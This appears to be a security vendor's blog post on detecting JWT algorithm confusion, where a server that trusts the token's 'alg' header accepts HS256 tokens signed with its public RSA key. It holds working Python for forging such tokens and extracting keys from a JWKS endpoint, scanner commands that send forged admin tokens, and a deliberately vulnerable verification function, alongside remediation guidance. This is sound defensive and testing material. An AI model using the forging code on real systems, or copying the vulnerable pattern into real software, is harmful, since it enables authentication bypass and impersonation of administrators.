---
title: "JWT Algorithm Confusion Attack Detection: Forging Tokens with Public Keys"
slug: "jwt-algorithm-confusion-attack-detection"
date: "2026-03-04"
updated: "2027-01-01"
author: "Bugb Security Team"
authorTitle: "Security Researchers"
excerpt: "Detect JWT algorithm confusion where switching RS256 to HS256 allows forging tokens with the public key."
category: "web-application-security"
---

# JWT Algorithm Confusion Attack Detection

JWT algorithm confusion happens when a server lets the token say how it should be checked. An attacker changes RS256 to HS256, signs a token with your public key and is let in as anybody. The fix is one line in most libraries. Name the algorithm you accept when you verify, and refuse every other.

## Executive Summary

JWT (JSON Web Token) algorithm confusion is a critical vulnerability that affects applications using asymmetric cryptography (RS256, ES256) for token verification. When an application accepts the algorithm specified in the token header without proper validation, attackers can switch from asymmetric to symmetric verification (HS256), using the public key as the HMAC secret.

**The result?** Complete authentication bypass. An attacker can forge valid tokens for any user, including administrators.

> **Key Insight**: You cannot see this hole by reading responses. You have to forge a token with the public key, send it, and see whether the server takes it.

### Quick Stats

| Metric | Value |
|--------|-------|
| **CVSS Score** | 9.1 (Critical) |
| **CWE** | CWE-327 (Broken Crypto), CWE-347 (Improper Signature Verification) |
| **Affected Libraries** | PyJWT <2.4.0, jose <4.0.0, jsonwebtoken <9.0.0 |
| **Detection Complexity** | High (requires crypto operations) |
| **Exploitation Difficulty** | Medium (once public key is obtained) |

---


> **Run this check with CERT-X-GEN** — the polyglot security scanner that executes templates in real programming languages. [Get the templates](https://github.com/Bugb-Technologies/cert-x-gen-templates) | [Install CERT-X-GEN](https://github.com/Bugb-Technologies/cert-x-gen)
>
> **Related templates:** [`web/auth-bypass/`](https://github.com/Bugb-Technologies/cert-x-gen-templates/tree/main/templates/web/auth-bypass) *(dedicated JWT confusion template coming soon)*

## Understanding the Vulnerability

### How JWT Signatures Work

JWTs use digital signatures to ensure integrity. The most common algorithms are:

| Algorithm | Type | Key Used for Signing | Key Used for Verification |
|-----------|------|---------------------|---------------------------|
| **HS256** | Symmetric | Shared Secret | Same Shared Secret |
| **RS256** | Asymmetric | Private Key | Public Key |
| **ES256** | Asymmetric | Private Key | Public Key |

### The Attack Mechanism

The attack exploits a subtle but devastating flaw: **what if the server uses the public key for HMAC verification when the algorithm is switched to HS256?**

```
┌─────────────────────────────────────────────────────────────────┐
│ ALGORITHM CONFUSION ATTACK │
├─────────────────────────────────────────────────────────────────┤
│ │
│ 1. Attacker obtains Public Key from JWKS endpoint │
│ ↓ │
│ 2. Attacker creates malicious JWT with admin claims │
│ ↓ │
│ 3. Attacker sets header algorithm to HS256 (was RS256) │
│ ↓ │
│ 4. Attacker signs token using Public Key as HMAC secret │
│ ↓ │
│ 5. Server receives token, reads algorithm: "HS256" │
│ ↓ │
│ 6. Server uses Public Key as HMAC secret for verification │
│ ↓ │
│ 7. Signature matches! AUTHENTICATION BYPASSED │
│ │
└─────────────────────────────────────────────────────────────────┘
```

### Why This Happens

Vulnerable code typically looks like this:

```python
# VULNERABLE: Trusts the algorithm from the token header
def verify_token(token, public_key):
 header = jwt.get_unverified_header(token)
 algorithm = header['alg'] # Attacker controls this!
 
 return jwt.decode(token, public_key, algorithms=[algorithm])
```

When an attacker changes `alg` from `RS256` to `HS256`, the `public_key` (a string like `-----BEGIN PUBLIC KEY-----...`) is used as an HMAC secret. Since the attacker knows this public key, they can sign any payload.

---

## What a simpler check tells you, and what this one adds

Finding the public key is the easy part. Many services publish it at `/.well-known/jwks.json`, and that is correct and not a problem. A scanner that reports the key has not found a hole.

The real test is whether your server accepts a token it should refuse. You take the public key, use it as if it were a shared secret, sign a token with HS256 and send it. A 401 or 403 is the right answer. A 200 means the server let the token choose its own algorithm.

Several tools can do this by hand, `jwt_tool` among them. A scripted check is worth having when you want to run it again after every change to the login code.

---

## The CERT-X-GEN Approach

CERT-X-GEN uses Python's `cryptography` and standard library to perform the actual attack, not just detect indicators.

### Detection Strategy

```
┌──────────────────────────────────────────────────────────────────┐
│ CERT-X-GEN DETECTION FLOW │
├──────────────────────────────────────────────────────────────────┤
│ │
│ Scanner ──────► Target: GET /api/user (capture JWT) │
│ │ │
│ ▼ │
│ Scanner ──────► JWKS: GET /.well-known/jwks.json │
│ │ │
│ ▼ │
│ Scanner: Parse JWT, extract header/payload │
│ │ │
│ ▼ │
│ Scanner: Convert JWKS to PEM format │
│ │ │
│ ▼ │
│ Scanner: Create HS256 signature using public key │
│ │ │
│ ▼ │
│ Scanner: Forge token with admin claims │
│ │ │
│ ▼ │
│ Scanner ──────► Target: GET /api/admin (forged JWT) │
│ │ │
│ ▼ │
│ Response 200 OK? ───► CRITICAL: Algorithm Confusion! │
│ Response 401/403? ──► Not vulnerable │
│ │
└──────────────────────────────────────────────────────────────────┘
```

### Key Advantages

1. **Actual Exploitation**: We don't guess—we prove the vulnerability exists
2. **Confirms Before It Reports**: A finding means the server accepted the forged token
3. **Evidence Collection**: Captures working exploit as proof
4. **Automatic Key Extraction**: Handles JWKS, PEM, and other formats

---

## Attack Flow Visualization

### Complete Attack Chain

**Phase 1: Reconnaissance**
- Identify JWT Usage
- Locate JWKS Endpoint
- Extract Public Key

**Phase 2: Analysis**
- Capture Valid JWT
- Decode Token Structure
- Identify Target Claims

**Phase 3: Exploitation**
- Convert Key to PEM
- Switch Algorithm to HS256
- Sign with Public Key
- Forge Admin Token

**Phase 4: Verification**
- Send Forged Token
- Analyze Response
- VULNERABLE or SECURE

### Token Transformation

```
┌─────────────────────────────────────────────────────────────────┐
│ ORIGINAL TOKEN (RS256) │
├─────────────────────────────────────────────────────────────────┤
│ Header: {"alg": "RS256", "typ": "JWT"} │
│ Payload: {"sub": "user123", "role": "user", "exp": 1234567890} │
│ Signature: <signed with server's PRIVATE key> │
└─────────────────────────────────────────────────────────────────┘
 │
 │ Algorithm Confusion Attack
 ▼
┌─────────────────────────────────────────────────────────────────┐
│ FORGED TOKEN (HS256) │
├─────────────────────────────────────────────────────────────────┤
│ Header: {"alg": "HS256", "typ": "JWT"} ◀── Changed! │
│ Payload: {"sub": "admin", "role": "admin", "exp": 9999999999} │
│ Signature: <signed with server's PUBLIC key as HMAC secret> │
└─────────────────────────────────────────────────────────────────┘
```

---

## Template Deep Dive

### Core Attack Implementation

```python
def forge_hs256_token(payload: Dict, secret: bytes, header: Optional[Dict] = None) -> str:
 """
 Forge a JWT using HS256 with provided secret.
 
 This is the CORE of the algorithm confusion attack:
 We use the RS256 public key bytes as an HS256 HMAC secret.
 """
 if header is None:
 header = {"alg": "HS256", "typ": "JWT"}
 
 # Encode header and payload
 header_b64 = base64url_encode(json.dumps(header, separators=(',', ':')).encode())
 payload_b64 = base64url_encode(json.dumps(payload, separators=(',', ':')).encode())
 
 # Create HMAC-SHA256 signature using PUBLIC KEY as secret!
 message = f"{header_b64}.{payload_b64}".encode()
 signature = hmac.new(secret, message, hashlib.sha256).digest()
 signature_b64 = base64url_encode(signature)
 
 return f"{header_b64}.{payload_b64}.{signature_b64}"
```

### Key Extraction from JWKS

```python
def extract_public_key_from_jwks(jwks_data: Dict) -> Optional[bytes]:
 """
 Extract public key from JWKS format and convert to PEM.
 """
 keys = jwks_data.get('keys', [])
 
 for key in keys:
 if key.get('kty') == 'RSA' and key.get('use', 'sig') == 'sig':
 # Extract RSA components
 n = int.from_bytes(base64url_decode(key['n']), 'big')
 e = int.from_bytes(base64url_decode(key['e']), 'big')
 
 # Construct and convert to PEM
 public_numbers = RSAPublicNumbers(e, n)
 public_key = public_numbers.public_key(default_backend())
 
 return public_key.public_bytes(
 encoding=serialization.Encoding.PEM,
 format=serialization.PublicFormat.SubjectPublicKeyInfo
 )
 
 return None
```

---

## Usage Guide

### Basic Usage

```bash
# Scan a target for JWT algorithm confusion
cxg scan --scope auth.example.com --templates jwt-algorithm-confusion.py

# With explicit port
cxg scan --scope auth.example.com --ports 8443 --templates jwt-algorithm-confusion.py

# JSON output
cxg scan --scope auth.example.com --templates jwt-algorithm-confusion.py --output-format json

# Verbose output
cxg scan --scope auth.example.com --templates jwt-algorithm-confusion.py -v
```

### Direct Template Execution

```bash
# Run the Python template directly
python3 jwt-algorithm-confusion.py auth.example.com --port 443 --json
```

### Expected Output (Vulnerable)

```json
{
 "findings": [{
 "template_id": "jwt-algorithm-confusion",
 "severity": "critical",
 "confidence": 95,
 "title": "JWT Algorithm Confusion Vulnerability",
 "description": "JWT Algorithm Confusion vulnerability detected...",
 "evidence": {
 "jwks_found": true,
 "original_algorithm": "RS256",
 "forged_token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
 "verification_status": 200,
 "vulnerable": true
 }
 }]
}
```

### Expected Output (Not Vulnerable)

```json
{
 "findings": [{
 "template_id": "jwt-algorithm-confusion",
 "severity": "info",
 "title": "JWKS Endpoint Exposed - Algorithm Confusion Not Exploitable",
 "description": "JWKS found at ... Algorithm confusion attack was attempted but server properly validates algorithms.",
 "evidence": {
 "jwks_found": true,
 "vulnerable": false
 }
 }]
}
```

---

## Reading the Results

Run it only on systems you own or have written permission to test.

| What you see | What it means | What to do |
|--------------|---------------|------------|
| **CRITICAL**, `vulnerable: true` | The server accepted a token signed with its own public key | Pin the accepted algorithms, as shown in the next section, then rotate the keys |
| **INFO**, `jwks_found: true` | The public key is published and the forged token was refused | Nothing to fix. A public JWKS endpoint is normal |
| No finding | No JWKS endpoint was found | The app may not use JWT, or the endpoint has another path |

**Key point**: a current JWT library that is told which algorithm to expect refuses this attack. The risk sits in older libraries, and in code that lets the token choose its own algorithm.

---

## Defense & Remediation

### Secure Implementation

```python
# SECURE: Explicitly specify allowed algorithms
import jwt

def verify_token_secure(token: str, public_key: str) -> dict:
 """Secure token verification."""
 try:
 payload = jwt.decode(
 token,
 public_key,
 algorithms=['RS256'], # Only allow RS256!
 options={
 'require': ['exp', 'iat', 'sub'],
 'verify_exp': True,
 'verify_iat': True,
 }
 )
 return payload
 except jwt.InvalidAlgorithmError:
 raise AuthenticationError("Invalid token algorithm")
 except jwt.ExpiredSignatureError:
 raise AuthenticationError("Token expired")
 except jwt.InvalidTokenError as e:
 raise AuthenticationError(f"Invalid token: {e}")
```

### Defense Checklist

**Configuration:**
- Specify allowed algorithms explicitly
- Use asymmetric algorithms (RS256/ES256)
- Implement key rotation

**Validation:**
- Verify algorithm matches key type
- Validate all required claims
- Check token expiration

**Monitoring:**
- Log authentication failures
- Alert on algorithm mismatches
- Monitor for token reuse

### Framework-Specific Fixes

| Framework | Secure Configuration |
|-----------|---------------------|
| **Python (PyJWT)** | `jwt.decode(token, key, algorithms=['RS256'])` |
| **Node.js** | `jwt.verify(token, key, { algorithms: ['RS256'] })` |
| **Java (jjwt)** | `Jwts.parserBuilder().setSigningKey(key).build()` |
| **Go** | `token.Method == jwt.SigningMethodRS256` |
| **Spring Boot** | `@JwtDecoder(algorithms = {"RS256"})` |

---

## Extending the Template

### Adding New JWKS Endpoints

```python
# Add custom endpoint patterns
self.jwks_endpoints.extend([
 '/custom/auth/jwks',
 '/api/v2/.well-known/jwks.json',
])
```

### Supporting Additional Algorithms

```python
# Test ES256 -> HS256 confusion
asymmetric_algs = ['RS256', 'RS384', 'RS512', 'ES256', 'ES384', 'ES512']
```

### Integration with CI/CD

```yaml
# GitHub Actions example
- name: JWT Security Scan
 run: |
 cxg scan \
 --scope ${{ secrets.STAGING_URL }} \
 --templates jwt-algorithm-confusion.py \
 --output-format sarif \
 --output results.sarif
```

---

## Where to go next

A token can be checked correctly and still open the wrong record. [Tenant isolation testing](https://www.bugb.io/solutions/tenant-isolation-testing) covers that next step. When you fix the check, [make sure the fix did something](https://www.bugb.io/blogs/the-fix-that-passed-every-test-and-fixed-nothing).

## References

### Academic Papers & Research

1. McLean, T. (2015). "Critical vulnerabilities in JSON Web Token libraries"
2. Auth0 Security Advisory (2015). "Algorithm Confusion in JWT"
3. PortSwigger Research (2022). "JWT attacks and best practices"

### CVE Database

| CVE | Library | Description |
|-----|---------|-------------|
| CVE-2022-29217 | PyJWT | Key confusion when all default algorithms are allowed |
| CVE-2015-9235 | jsonwebtoken | Algorithm not validated |
| CVE-2022-21449 | Java ECDSA | Psychic signatures |

### Tools & Resources

- [jwt.io](https://jwt.io) - JWT debugger and library list
- [OWASP JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [PortSwigger JWT Labs](https://portswigger.net/web-security/jwt)

---

